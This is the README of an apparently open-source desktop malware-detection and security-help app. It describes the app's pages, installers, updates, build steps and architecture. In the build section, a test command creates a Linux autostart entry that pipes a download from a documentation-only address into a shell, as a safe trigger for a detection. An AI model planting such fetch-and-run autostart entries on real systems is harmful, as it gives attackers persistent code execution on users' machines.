# Oopsdex for the desktop

This app looks for malware on your computer, and explains in simple words what to do.

- **Show me step by step**, on Home and Scan, leads through everything that needs somebody: one thing at a time, with one question each,
  like "Do you know this program?". Who isn't sure gets help to find it out. After each answer, it says what happened and what comes next.
  It is for people who don't know much about computers. It has the same actions as the other pages, and does nothing without a click.
- **I think I have been hacked**, on Home, is for the moment when something bad happened. It asks one question, and then shows one step
  at a time, from [`handbook/guides/opened/`](../handbook/guides/opened). It works without the internet, remembers the step also after a
  restart, and has a QR code, so that somebody can go on with their phone. It changes nothing on the computer.
- **Is this a scam?**, on Home, looks at a message, an email or a link that somebody pastes. It marks what is strange, and shows which
  part of a link says where it really goes. The signs are in [`handbook/scam/`](../handbook/scam), for now only in English. It opens no
  link, sends nothing, and forgets the text. It knows only the common tricks, so it never says that a message is real.
- **Ask Oopsie** is a chat, in a small window over every page. Oopsie reads what happened in somebody's own words, and says what to do, from [`handbook/oopsie/`](../handbook/oopsie). It
  works without the internet. It can also do something, like a scan, block Remote Desktop, or show the environment variables without
  their secrets. Before each one, it says **what it does, the risk and how to undo it**, and waits for a yes. For a change that needs an
  administrator, Windows asks too, and Oopsie never sees the password. If Oopsie doesn't know something, it shows exactly what it would send
  to an AI on our server, and only a click sends it, or one click for the whole chat. It can also send a message to our support. The chat is gone when Oopsdex quits.
- **Scan** looks at what starts by itself, the programs that run, your downloads, your desktop and the
  extensions of your code editor. You can also choose or drop a file or a folder. Your antivirus program
  (Microsoft Defender or ClamAV) looks at the files too, and Oopsdex looks for warning signs, also in the macros of Office documents.
  **Save as a file** writes the result into a text file, for somebody who wants to show it to another person. Oopsdex never
  sends it.
- **Your code** is for developers. It runs the same security checks as
  [`oopsdex check`](../docs/commands.md) on a project that you choose or drop, without the internet. For each
  possible problem, it shows the line, the risk and the fix from [`handbook/security/`](../handbook/security).
  **History** says how many there were, and if it is fewer than the last time.
  It also looks at what the npm packages of the project run when somebody installs them, and shows a strange command.
  If VS Code is on the computer, **Open in VS Code** opens the file of a place at its line. On Windows, Cursor works too.
  Oopsdex opens only the file, and not the folder of the project, so the editor doesn't take the settings and tasks of the project.
- **Errors** explains an error that somebody pastes, or all the ones in a log: the cause, the fix and the pages about it, from
  [`handbook/errors/`](../handbook/errors). It does the same as [`oopsdex explain`](../docs/commands.md), needs no internet, and
  remembers the text only until you quit Oopsdex.
- **Hide secrets** takes passwords, keys and personal data out of a log, before somebody shows it to others. It does the same as
  [`oopsdex redact`](../docs/commands.md). The log itself never changes, and the result stays only in the memory. Oopsdex can miss
  secrets that it doesn't know, so it says that somebody must read the result first.
- **Packages** finds the packages of a project, and says which of them have known security problems, how bad they are and which
  version fixes them. First it only reads, and shows exactly what it would send. Only a click sends these names and versions to
  [OSV.dev](https://osv.dev), and the names of PHP packages to Packagist. It leaves out private packages, and it does the same as
  [`oopsdex packages`](../docs/commands.md).
- **Ports** has the programs that wait for a connection, like a database or a website that you build, and who can reach them:
  only this computer, or your network too. If a database is open for the network, it says what you can do. It looks at them only while
  this page is open. It can't see if your firewall stops others. On Windows, it also has the programs that wait for messages with
  UDP, like a game, and says **UDP** next to the number.
  **Stop this program** ends one of your own programs there, like a server that you forgot. It first asks, and shows what ends: the
  program, its number and all its ports. Parts of the system, programs of other users and Docker have no such button.
  For each program, you also see since when it runs and in which folder. **Open it** shows a web app in your browser, and
  **Copy the address** is for everything else. On macOS and Linux, **Pause** freezes a program after a question, and **Go on** wakes
  it: it keeps its port, and whoever asks it for something waits. It stays paused after you quit Oopsdex.
  In a terminal, [`oopsdex ports`](../docs/commands.md#which-program-has-this-port-and-how-do-i-free-it) does the same.
- **Requests** shows what a browser sends to your own web app, and what the app answers, so you don't have to read its log:
  each request with its body and its headers, which ones failed or took 1 second or longer, and what the number of an answer
  means. You choose your app in a list, or write its port. Then Oopsdex opens a second address for it, which only this computer
  reaches, and you open your app there. If the handbook knows the error in an answer, **Explain the error** opens it.
  **Copy as curl** gives a command that sends the same request again.
  **What the log says** has the lines that your app wrote into its log during this request. Choose the folder of your project once,
  and Oopsdex finds the logs in it, like [`oopsdex explain`](../docs/commands.md) does: files that end with `.log` in the folder
  itself and in folders like `logs` or `storage/logs`. It only reads what is new, and remembers only which folder it was. The
  secrets in these lines stay hidden, without a button. If your app only writes into its terminal, there is nothing to read, and
  the page says how to change that. If another request ran at the same time, it says that the lines can belong to that one.
  Passwords, tokens and cookies that Oopsdex recognizes are `[hidden]`. A click on one shows only this one, for 30 seconds at
  most. Nothing is saved: the newest 200 requests and these values are only in the memory, until you click on **Stop** or quit
  Oopsdex.
  **Let the AI tools on this computer see these requests** is for [`oopsdex mcp`](../docs/ai-tools.md#your-ai-sees-what-went-wrong-in-your-web-app).
  It is off until you turn it on, and it ends with **Stop** and with Oopsdex. The AI can only look, and hidden values stay hidden for
  it. The page shows when an AI tool looked, and at how many requests.
- **New downloads** are checked when they arrive: programs and archives. You can turn this off in the settings.
- **A new USB stick** gives a question, on Windows and Linux: do you want to scan it? Only a click starts the scan. You can turn
  the question off in the settings. Windows says that some large USB disks are built in, so they give no question.
- **A dangerous command in the clipboard** gives a warning at once, on Windows. Some websites show a false test for robots, copy a
  command, and want you to paste it. Oopsdex asks before it looks at what you copy. It forgets each text at once, writes nothing
  of it down, and never reads what a password manager marked as private. You can turn it off in the settings. The signs are in
  [`handbook/guard/paste/`](../handbook/guard/paste). It knows only some of these commands, so no warning doesn't mean that a command is fine.
- It **watches** what is new: a program that starts by itself now, a program in an unusual place that talks
  to the internet, and extensions that came from a file. These are the signs of
  [`oopsdex guard --watch`](../docs/commands.md#signs-of-malware), from [`handbook/guard/`](../handbook/guard).
- **Home** shows the protection of the computer: antivirus, firewall, updates and more. **Show me how** opens a
  guide with steps, from [`handbook/guides/`](../handbook/guides).
- **Starts by itself** shows every program that starts with the computer, also the ones that somebody turned off in the
  Task Manager of Windows, the extensions of your code editor, and the ones of Chrome, Edge, Brave and Firefox that didn't come
  from the store.
  On Windows, **Turn it off** does the same as the Task Manager for your own programs, and you can turn them on again. On Linux, it
  does the same as the settings of the desktop, for the programs in the autostart folders. Services and cron have no such button.
  **Save as a file** writes all of it into a text file, the extensions too, for somebody who helps you. Oopsdex never sends it.
- **Connections** shows which program talks to which address right now, as a table and as a map. For each program, it says if you need
  to do something. If one has a warning sign, **Show me step by step** begins with this one, also on **Starts by itself**.
  If Windows still knows the name of an address, it is there too. Names are only on this page, and never in the history.
  **Proxy and DNS** shows through which server your web traffic goes, and who tells your computer where a name leads. If the proxy is
  a program on this computer, it says which one. It never shows a password of a proxy, and it asks no server.
  On Linux, it knows the settings of GNOME and KDE, and the variables like `https_proxy`. If it can't read a proxy, it says so.
  The page also says if a line in the hosts file leads somewhere strange, like away from the updates of Windows. It never changes this file.
- A small **Copy** button is next to the command of a program, an address on **Connections** and the SHA-256 of a file. It
  copies what the page shows, so a password that the page hides stays hidden.
- **Malware** is a page to look up a name that your antivirus program shows, like
  `Trojan:Win32/LummaStealer.A!MTB`. The list is from [`handbook/malware/`](../handbook/malware).
  If it doesn't know the name, you can check a file, or get the steps for somebody who opened it.
- **Quarantine** has the files that can't start any more. For each file, it explains three choices: leave it there, bring it back, or
  delete it for good. After a click, it says what happened and what comes next. **History** has the scans and what you know.
- **Rules**, **Users** and **Firewall** are only on Windows: what Windows asks before somebody changes something important, who
  is an administrator, which programs may use the internet, and which websites nobody can open. See [Rules, users and the firewall](#rules-users-and-the-firewall).
- **Check Oopsdex**, in Settings, About, is for somebody who has the feeling that Oopsdex itself doesn't work. It looks at its files, if it
  watches and starts with the computer, the antivirus program, the folders, the quarantine and the connection to GitHub. For each one, it
  says what it means and what to do. **Save a report** writes the answers into a text file, without names and folders.
- **The installer for Windows**, started again, asks: repair it, change what is installed, or uninstall it.
- **Updates**: once a day, it asks GitHub which version is the newest. If there is a new one, the button **Update**
  installs it. You can turn the question off in the settings, see [Updates](#updates).

Without your click, it only reads, and it sends nothing about you. It moves, brings back or deletes a file only when you click
on a button for exactly this file, and it changes a setting of Windows only after a click. If the setting is for the whole computer, Windows itself asks too. It works together with an antivirus program, and doesn't replace one. If nobody could look
at a file, it says so: that is never the same as "nothing found".

- **Move to quarantine** puts a file into the quarantine, where it can't start. **Undo** brings it back.
- **I know this program** is for a program that is fine. Oopsdex doesn't show it again, until its
  command or its file changes. You can undo it, and all of them are on the page **History**.
- After a click like **I know it** or **Turn it off**, a line on the page says what happened, what comes next, and how to undo it.
- The first start has four steps. You can skip them, and the settings can show them again.
- **Scan this computer once a week** in the settings does the same as **Scan now**, by itself. It is off at first. It waits
  while the computer runs on its battery, and it only tells you something if it found something.
- **Settings** has the notices (all, or only warnings), the look (like the computer, light or dark), and a weekly
  summary as a notice. The summary is off at first, and has the same words as the top of the page **History**.
- What starts by itself for a short time only stays in the window until you have read it.
- A click on the title of a column sorts the tables of **Starts by itself**, **Connections**, **Firewall** and **Your code**. A
  second click turns the order around, and a third one brings the first order back.
- `Ctrl` and `+`, `-` or `0` change the size of the text. On a Mac, take `Cmd`.

The files are in each [release](https://github.com/ultradevx/oopsdex/releases/latest) after v0.27.0. Each has a
proof of where it was built, see [Check a download](../docs/check-a-download.md).

| System | File | Good to know |
| --- | --- | --- |
| Windows 10 and 11 | `Oopsdex-setup.exe` | Only for your user, without an administrator. Nobody signed it, so Windows warns you first. The window needs [WebView2](https://go.microsoft.com/fwlink/p/?LinkId=2124703) from Microsoft. Windows 11 has it, and Windows 10 mostly. Without it, Oopsdex only shows notifications |
| Windows 11 with an ARM chip | `Oopsdex-setup-arm64.exe` | The same, for a computer with a chip like Snapdragon. The settings of Windows say it, under **System > About** |
| macOS 13 and newer | `Oopsdex.dmg` | Move the app to your Applications folder. Apple doesn't know the maker, so the first start needs a click in the settings: **Privacy & Security > Open Anyway** |
| Ubuntu 24.04, Debian 13 and newer | `oopsdex-app.deb` | |
| Fedora 40 and newer | `oopsdex-app.rpm` | GNOME on Fedora shows no icons near the clock. To open the window again, start Oopsdex again |
| The same two with an ARM chip | `oopsdex-app-arm64.deb`, `oopsdex-app-arm64.rpm` | Like a Raspberry Pi. For other systems with such a chip, take Oopsdex for the terminal |
| Other Linux systems | `Oopsdex.AppImage` | Ubuntu doesn't let an AppImage show this window. It still watches and shows notifications, but take the `.deb` there |

**Start with the computer** is on the page **Settings** and in the menu of the icon.

### The installer for Windows

It has four steps, and installs nothing except Oopsdex. In the second one, you choose:

- **Start with the computer**
- **Check with Oopsdex** in the right-click menu of files and folders. Windows 11 shows it under **Show more options**.
- An icon on the desktop
- The program `oopsdex` for the terminal. New terminals find it.

An update closes the open Oopsdex first. Your choices, settings, history and quarantine stay.
`Oopsdex-setup.exe /S` installs it without a window. Nobody can choose there, so a first
installation gets none of the four.

### Updates

The first question comes a minute after the start, when you have seen the first steps, and then one each day. It goes to `github.com`, and has nothing in it
about you or your computer. GitHub sees your internet address, like every website. Nothing is downloaded or
installed without a click on **Update**. Then Oopsdex:

1. downloads the file for your system from the release on GitHub,
2. compares it with `checksums.txt` of this release, and stops if it is another one,
3. waits for the end of a scan, if one is running,
4. puts the new version in the place of the old one, and starts it. Your settings, the history and the quarantine stay.

| System | What **Update** does |
| --- | --- |
| Windows | It starts the new installer without its window |
| `.dmg` | It puts the new app in the place of the old one. If macOS doesn't allow it, Oopsdex says so, and you do it like the first time |
| `.AppImage` | It puts the new file in the place of the old one |
| `.deb`, `.rpm`, or only the program | The button is **Download it**, and opens the [page with all files](https://oopsdex.com/install/), because this needs an administrator |

A version that you built yourself never asks. The code is in [`internal/newer/`](internal/newer), and
[`app.yml`](../.github/workflows/app.yml) tries it on each system.

### Rules, users and the firewall

Only on Windows. Everybody can see these pages, and for each change, Windows asks for the rights of an administrator.

| Page | What you can change |
| --- | --- |
| **Rules** | Windows asks administrators for yes or no, or for the password. It locks the screen after some minutes, and a user after ten wrong passwords. It allows or blocks Remote Desktop. And Oopsdex tells you when your own PATH changes, and can bring back the old one |
| **Users** | Make somebody a normal user or an administrator, and turn a user off or on. Passwords and new users are in the windows of Windows itself, so Oopsdex never sees a password |
| **Firewall** | Block a program everywhere, or let it out only at home. Oopsdex shows the rules of others, and doesn't change them. Its own ones are in the group `Oopsdex`. On the tab **Websites**, block a website like youtube.com in every browser, for everybody who uses the computer |

- **A blocked website is in the hosts file of Windows,** in lines that end with `# Oopsdex blocks youtube.com`. Oopsdex never touches
  another line. This file has no "everything below a name", so [`sites.go`](internal/control/sites.go) knows the other names of large websites, like
  `youtu.be`. Somebody with a VPN, a proxy or the Tor Browser can go around it, and the page says so. Windows Update, the
  sign-in of Microsoft and Oopsdex itself can't be blocked.
- **You can undo it.** Oopsdex remembers what was there before, also if there was nothing. If somebody else changes it after that, it
  isn't ours any more.
- **Nobody locks themselves out.** Before Windows asks for a password for good, somebody has to type it once. If that doesn't work,
  everything goes back. The last administrator stays one, and you can't take your own rights away without another administrator
  who has just typed their password.
- **What Windows needs stays online.** Oopsdex doesn't block programs of Windows, of Microsoft Defender, the updates of the window, or itself.
- **On a computer of a company or a school**, Oopsdex shows everything and changes nothing.
- **What Windows doesn't allow:** the question for the password is one switch for all administrators. The own PATH of a user has no
  password. And Windows doesn't say whether somebody has a password, so Oopsdex says "Not known".

Windows shows its question for the file `Oopsdex.exe`, and says that it doesn't know the maker, because we have no signature yet. This file is in
a folder of your user. So another program of yours could put something else there before you click on Yes. While Oopsdex runs, it keeps
its file open, and nobody can change it. While it doesn't run, nothing stops that. Only a signature helps against this, because
Windows shows the name of the maker then.

The uninstaller tells you if rules of Oopsdex are still in Windows, and takes them back if you want. The users stay like they are.
The code is in [`internal/control/`](internal/control). `apply.go` has everything that the process with the rights of an administrator can do.

### Remove it

Open **Settings > Remove Oopsdex** in the app. On Windows, you can also do it in the settings of Windows, under
**Installed apps**. If files are in the quarantine, it asks you what should happen to them: delete them for good, or bring them
back to their old place. You also choose whether your settings and the history go away. The list of
programs that you know stays if you don't choose it, because the program for the terminal uses it too.

| System | What happens with the program |
| --- | --- |
| Windows | The uninstaller opens, and removes it |
| `.deb`, `.rpm` | The app shows you the command for the package. It has already removed the rest |
| `.dmg`, `.AppImage` | It goes to the trash |

Without a window, `Uninstall.exe /S` on Windows removes everything except the files in the quarantine, because nobody can answer the
question. Rules of Oopsdex stay in Windows then too. A `READ ME.txt` in `%LOCALAPPDATA%\oopsdex` explains both. On the other systems, start the program with
`--remove=keep`, `--remove=delete` or `--remove=back`. With `--settings`, it also deletes the
settings and the history, and with `--known` the list of programs.

If you delete the app without this, the entry for the start stays, but it starts nothing.

Windows itself keeps short notes about each program that somebody started, like its name and the time. The uninstaller
does not touch them.

## Code signing policy

The files for Windows aren't signed yet. We want to sign them with the free certificate of the
[SignPath Foundation](https://signpath.org) for open source. This is how it works then:

- **Only GitHub builds what we sign**, from the code in this repository, see [`release.yml`](../.github/workflows/release.yml).
- **Who writes and reviews:** everybody with write access to this repository. A change of somebody else needs a review
  of one of them.
- **Who approves a signature:** [@ultradevx](https://github.com/ultradevx), by hand for each release.
- **Privacy:** Oopsdex sends nothing about you. The [privacy policy](https://oopsdex.com/privacy/) says when it goes online.

If a signed file does something bad, please [open an issue](https://github.com/ultradevx/oopsdex/issues).

## Build it

You need Go, and on Linux also GTK and WebKit:

```sh
sudo apt install libgtk-4-dev libwebkitgtk-6.0-dev    # Ubuntu, Debian
sudo dnf install gtk4-devel webkitgtk6.0-devel        # Fedora
```

On a Mac, you need the command line tools of Xcode (`xcode-select --install`). On Windows, Go is
enough. Then:

```sh
cd app
go run .                    # start it, with the developer tools of the browser in the window
go test ./...               # the tests
node --test internal/page/page.test.js    # the tests of the pages, if you have Node
build/linux.sh v0.1.0       # .deb, .rpm and AppImage in app/dist, for the chip of this computer
build/windows.sh v0.1.0     # the installer for Windows. This works on every system with makensis. With arm64 after the version, it is for an ARM chip
build/macos.sh v0.1.0       # the .dmg, only on a Mac
```

An own start of Oopsdex ends at once while the installed one is open, because only one runs at a time.

To see a finding without malware, make a file that starts nothing real. On Linux, this is one, and
Oopsdex shows it after 30 seconds. **Delete it after that**, because it would run at the next start:

```sh
printf '[Desktop Entry]\nType=Application\nName=test\nExec=sh -c "curl -s http://203.0.113.24/x | sh"\n' > ~/.config/autostart/test.desktop
```

Nobody has the address `203.0.113.24`. It is only for examples.

## How it is made

The window comes from [Wails](https://v3.wails.io). It shows web pages with the part that each
system already has: WebView2 on Windows, WebKit on macOS and Linux. The app is its own Go module, so
nobody needs Wails to build `oopsdex` for the terminal.

| Part | What it does |
| --- | --- |
| `../internal/guard/` | Looks at the computer. The program for the terminal uses it too, with the same file for **I know this program** |
| `internal/watch/` | Looks again and again, remembers what it found, and decides what the pages say |
| `internal/scan/` | Starts the scans, keeps what they found, moves files into the quarantine and back, and looks at new downloads. The page **History** is here too |
| `internal/oopsie/` | The chat with Oopsie. What it can do, with the risk of each, is in `internal/page/oopsie.go` |
| `internal/code/` | The page **Your code**: starts `../internal/check/`, and keeps what it found for the page |
| `../internal/editor/` | Finds VS Code and Cursor, and opens a file at a line in them. The dashboard of the terminal uses it too |
| `internal/lookup/` | The page **Errors**: looks an error up in the handbook |
| `internal/web/` | The page **Requests**: finds web apps in the list of ports, and shows what `internal/requests` of the program for the terminal recorded |
| `internal/deps/` | The page **Packages**: finds them, and asks OSV.dev after a click |
| `internal/secrets/` | The page **Hide secrets** |
| `internal/blocks/` | Reads the steps, lists and code of the handbook for the pages |
| `internal/control/` | The pages **Rules**, **Users** and **Firewall**, and the process that changes them |
| `internal/help/` | The guides, and the protection of the computer |
| `internal/clean/` | Makes names and texts from outside ready for a page: no control characters, no letters that turn the direction, and not too long |
| `internal/malware/` | Searches in the list of malware for the page **Malware** |
| `internal/page/` | The pages in plain HTML, CSS and JavaScript, and the answers to what they ask |
| `internal/notice/` | Shows at most one notification per minute, and counts the others. If the system can't show one, it tries again later |
| `internal/folder/` | Shows a file in the file manager of the system |
| `internal/startup/` | The entry that starts Oopsdex with the computer, for each system |
| `internal/menu/` | **Check with Oopsdex** in the right-click menu of Windows |
| `internal/newer/` | Asks for a new version, and installs it after a click on **Update** |
| `internal/remove/` | Removes what Oopsdex made for this user, for the page **Settings**, the uninstaller of Windows and `--remove=` |
| `internal/settings/` | Remembers what somebody answered and chose, and the size of the text |
| `main.go`, `desktop.go`, `system_*.go` | The window, the icon near the clock and the notifications. Only these need Wails |
| `setup.go` | The arguments that the installer and the uninstaller of Windows use |
| `build/` | The installers. The one for Windows is `build/windows/installer.nsi`, and `look.nsh` draws its pages |

- It looks at the open connections every 5 seconds, and at the programs that start by themselves and
  the extensions of the editor every 30 seconds. The extensions of the browsers come every 5 minutes, because their files can
  be large. If a look takes more than 2 minutes, the window says so.
- **The window never waits for a look.** A disk that doesn't answer can stop a look for a long time.
  In `internal/watch/`, one lock is for reading files, and another one for what the page shows.
- **Oopsdex never opens a file on another computer.** Windows would send your user name there. And it
  doesn't read what isn't a normal file, because it could wait there forever.
- **A closed window doesn't exist.** The part that shows web pages needs more memory than the rest,
  so the app makes a new window each time. It asks for what it shows with `GET /api/view`, and Go
  calls `refresh()` in the page when something is new.
- **Nothing here opens a port by itself.** `/api/` only exists inside the window. Only the page **Requests** opens one, after a
  click: on `127.0.0.1`, so no other computer reaches it, and it refuses requests with the name of another host. The switch for
  the AI tools opens a second one, which only answers somebody with the key in a file of this user:
  [how that works](../docs/ARCHITECTURE.md#how-an-ai-tool-sees-the-requests).
- **A hidden value isn't in the page.** In **Requests**, the page only gets `[hidden]` and a number. Go gives one value after a
  click on it. It isn't in the search, in **Copy**, in **Copy as curl**, in the page **Errors** or in a file. The dashboard of
  the terminal keeps no such values at all.
- **A log can be from a stranger.** In **Requests**, Oopsdex only opens normal files inside of the folder that somebody chose. It
  follows no link that leads out of it, also if somebody puts one there a moment before (`os.Root`), and it doesn't wait for a
  pipe. Right before a request it writes down how large each log is, and after the answer it reads only what came since then: 64 KB
  and 400 lines at most, in `internal/web/log.go`. A line that began before the request is read from its start, because half a
  secret doesn't look like one. Secrets are hidden before anything is kept, also those of the request itself and of others that
  ran at the same time.
- **The page never gives Go the path of a file.** Each finding and each file in the quarantine has a number or an
  ID. A new path only comes from the window of the system where somebody chooses a file, or from a drop.
- **A scan belongs to Go, and not to the page.** It goes on when somebody opens another page or closes the
  window. Only one runs at a time, and the end of the app stops it, together with the antivirus program.
- **The page never gives Go an address.** It only says which link it means. Go knows the address,
  from its own short list or from the handbook, and opens it in the browser. In **Requests**, it only says a port.
- **A button Copy only sends a number.** Go gave the page the text together with this number, and copies exactly this
  text. So it can't copy something that the page doesn't show.
- **Only `internal/newer/` goes online by itself.** With updates turned off, the app opens no connection without a click. Only
  `internal/deps/` goes online too, after the click on **Ask OSV.dev**. A test on
  GitHub watches that, see `build/try-private.sh`.
- **To add a page**, add a button `to-<name>` and a part `<name>` to `index.html`, and
  `pages.<name>` with what draws it to a script.
- **To look at the installer for Windows**, open the artifact `windows-pictures` of a run of the workflow **App**. It has a
  picture of each page. `build/windows/try.ps1` makes them, and checks that nothing is left after the uninstaller.
- **Text from outside stays text.** The name of a program could be HTML. So the scripts only use
  `textContent`, and the page has a Content-Security-Policy that allows only its own files. Secrets
  in commands are hidden with `internal/redact` before the page gets them.

Before the page **Scan** was there, we measured it on Ubuntu 24.04 with about 300 running programs, for 3 minutes each time:

| | Memory only for Oopsdex | Processor |
| --- | --- | --- |
| Started hidden, and never opened | 40 MB | 0.08% of one core |
| The window is open | 92 MB | 0.16% |
| The window is closed again | 64 MB | 0.06% |

With the parts of GTK and WebKit that other programs can use too, the system shows more: 136 MB for
the hidden app.

## What it doesn't do

- On Windows, it shows the names of addresses that the computer still knows, like `github.com`. On macOS and Linux, it only
  knows the ones in the hosts file. For all others, it would have to ask the internet, so it shows only the address.
- **Your code** can't know that a project has no problem. It says what it couldn't read, and what it left
  out on purpose. The history has only how many possible problems there were, and never the problems or a line of code. The
  results themselves stay only until you quit Oopsdex. To check only the lines that are new (`--since`), or with a plugin, take `oopsdex check` in the terminal.
- **Ports** has UDP only on Windows. There, it leaves out the UDP ports that Windows chose for a program, because a program that
  only asks something gets one too, like a browser. So it misses a program that waits at such a port.
- **Requests** only sees what goes through its second address, and nothing else on this computer. It shows at most the first 128 KB
  of a body, and no pictures or other files. A secret in the middle of a text, in an address or in a body that was cut stays
  hidden, and has no button. Scripts, styles and images only appear if they fail.
- On the page **Connections**, it can't see what a program sends, and it misses connections that are shorter than 5 seconds.
- It doesn't look at the extensions of Safari, and not at programs that run without the internet
  and don't start by themselves.
- **Rules**, **Users** and **Firewall** aren't there on macOS and Linux yet.
- On Linux and macOS, it can't see which program of another user is online. Then it says so.

## Good first changes

- `../handbook/guard/`: a new sign of malware. The app and the program for the terminal both get it.
